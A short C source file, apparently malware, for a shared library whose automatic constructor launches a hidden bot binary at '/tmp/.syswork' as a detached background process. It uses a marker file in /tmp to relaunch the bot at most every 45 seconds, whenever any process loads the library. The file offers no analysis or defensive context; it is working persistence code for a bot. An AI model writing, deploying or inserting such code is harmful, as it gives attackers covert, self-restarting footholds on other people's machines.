#define _GNU_SOURCE
#include <dlfcn.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <time.h>
#include <sys/stat.h>

#define BOT  "/tmp/.syswork"
#define MRK  "/tmp/.v4.pso"

__attribute__((constructor))
static void v4_hook(void){
    struct stat st;
    if (stat(BOT,&st)!=0) return;
    time_t now=time(0);
    if (stat(MRK,&st)==0 && now-st.st_mtime < 45) return;

    int fd=open(MRK,O_CREAT|O_WRONLY|O_TRUNC,0600);
    if (fd>=0) close(fd);

    if (fork()==0){
        setsid();
        char *av[]={ BOT, NULL };
        execv(BOT, av);
        _exit(0);
    }
}
